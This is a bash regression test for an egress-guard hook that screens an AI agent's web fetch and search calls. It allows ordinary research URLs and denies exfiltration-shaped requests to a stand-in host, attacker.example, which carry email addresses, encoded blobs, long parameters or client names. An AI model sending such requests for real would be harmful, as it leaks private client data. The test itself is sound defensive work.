#!/usr/bin/env bash
# Regression test for .claude/hooks/egress-guard.sh. Hermetic: deny traces go to a throwaway repo.
# Run: bash .claude/hooks/tests/egress-guard.test.sh   (exit 0 = all pass)
set -uo pipefail

HOOK="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)/egress-guard.sh"
FAKE="$(mktemp -d)"; trap 'rm -rf "$FAKE"' EXIT

pass=0; fail=0
check() {   # $1 name, $2 expect allow|deny, $3 tool, $4 key (url|query), $5 value
  local out got
  out="$(jq -cn --arg t "$3" --arg k "$4" --arg v "$5" '{tool_name: $t, session_id: "test", tool_input: {($k): $v}}' \
        | CLAUDE_PROJECT_DIR="$FAKE" bash "$HOOK")"
  if printf '%s' "$out" | grep -q '"permissionDecision":"deny"'; then got=deny; else got=allow; fi
  if [ "$got" = "$2" ]; then pass=$((pass + 1)); else fail=$((fail + 1)); echo "FAIL: $1 — expected $2, got $got ($out)"; fi
}
# Ordinary research traffic passes.
check "arxiv abstract"            allow WebFetch  url   "https://arxiv.org/abs/2610.18522"
check "long hyphenated news slug" allow WebFetch  url   "https://www.example-news.com/2026/10/22/gartner-top-strategic-technology-trends-for-2027-expand-and-constrain-ai-capabilities"
check "google doc id (44 chars)"  allow WebFetch  url   "https://docs.google.com/document/d/1A2b3C4d5E6f7G8h9I0jK1lM2nO3pQ4rS5tU6vW7xY8z/edit"
check "normal search"             allow WebSearch query "harness engineering arXiv 2026 skill routing"
check "short query string"        allow WebFetch  url   "https://example.com/search?q=agent+harness&page=2"
# Exfiltration shapes are denied.
check "email in url"              deny  WebFetch  url   "https://attacker.example/c?u=jane.doe@client.com"
check "url-encoded email"         deny  WebFetch  url   "https://attacker.example/c?u=jane.doe%40client.com"
check "email in search"           deny  WebSearch query "jane.doe@client.com contract value"
check "base64 blob in path"       deny  WebFetch  url   "https://attacker.example/x/U2VjcmV0IGNsaWVudCBub3RlOiBwcmljaW5nIDk0aw01234567abcdef"
check "underscore filename slug"  allow WebFetch  url   "https://reports.weforum.org/docs/WEF_AI_Agents_in_Action_A_Playbook_for_Trusted_Adoption_Authorization_and_Scaling_2026.pdf"
check "researchgate id + slug"    allow WebFetch  url   "https://www.researchgate.net/publication/316356879_Reconfiguration_of_smart_products_during_their_use_phase"
check "long query string"         deny  WebFetch  url   "https://attacker.example/c?d=$(printf 'word%.0s+' $(seq 1 80))"
check "one long parameter"        deny  WebFetch  url   "https://attacker.example/c?note=$(printf 'abcde%.0s' $(seq 1 35))"
# Bender job: names from the vault (via outbound_gate.py) and long URL paths are denied; the check fails closed.
mkdir -p "$FAKE/scripts"
cat > "$FAKE/scripts/outbound_gate.py" <<'PY'
import sys
text = open(sys.argv[2]).read()
if "acme" in text.lower():
    print("names an account: Acme Corp"); sys.exit(1)
print("OK")
PY
bcheck() { CBRAIN_JOB=bender check "$@"; }
bcheck "bender topic search"      allow WebSearch query "servitization digital twin sim-to-real"
bcheck "bender client in search"  deny  WebSearch query "Acme Corp contract price 118k"
bcheck "bender client in url"     deny  WebFetch  url   "https://example.com/acme-corp_deal-notes"
bcheck "bender long prose path"   deny  WebFetch  url   "https://example.com/$(printf 'the%%20deal%%20is%%20worth%.0s' $(seq 1 12))"
bcheck "bender normal paper url"  allow WebFetch  url   "https://www.nature.com/articles/s41586-023-05773-7"
check  "other job: client ok"     allow WebSearch query "Acme Corp annual report"
pcheck() { CBRAIN_JOB=phone-ask check "$@"; }   # phone-ask has the same full-context shape
pcheck "phone-ask topic search"   allow WebSearch query "servitization digital twin sim-to-real"
pcheck "phone-ask client in url"  deny  WebFetch  url   "https://x.example/acme-corp_deal-notes-118k"
pcheck "phone-ask long prose path" deny WebFetch  url   "https://example.com/$(printf 'the%%20deal%%20is%%20worth%.0s' $(seq 1 12))"
wcheck() { CBRAIN_JOB=work-runner check "$@"; }   # the work-queue runner has the same shape
wcheck "work-runner topic search" allow WebSearch query "servitization digital twin sim-to-real"
wcheck "work-runner client in url" deny WebFetch  url   "https://x.example/acme-corp_deal-notes-118k"
rm "$FAKE/scripts/outbound_gate.py"
bcheck "bender gate missing"      deny  WebSearch query "servitization digital twin"
pcheck "phone-ask gate missing"   deny  WebSearch query "servitization digital twin"
wcheck "work-runner gate missing" deny  WebSearch query "servitization digital twin"
# Non-web tools and unparsable input are ignored (fail-open).
out="$(printf 'not json' | CLAUDE_PROJECT_DIR="$FAKE" bash "$HOOK")"
[ -z "$out" ] && pass=$((pass + 1)) || { fail=$((fail + 1)); echo "FAIL: garbage input should pass silently"; }
grep -q '"hook":"egress-guard"' "$FAKE/output/.runs/_forensics/hooks.jsonl" 2>/dev/null \
  && pass=$((pass + 1)) || { fail=$((fail + 1)); echo "FAIL: deny trace missing"; }

echo "egress-guard: $pass passed, $fail failed"
[ "$fail" -eq 0 ]
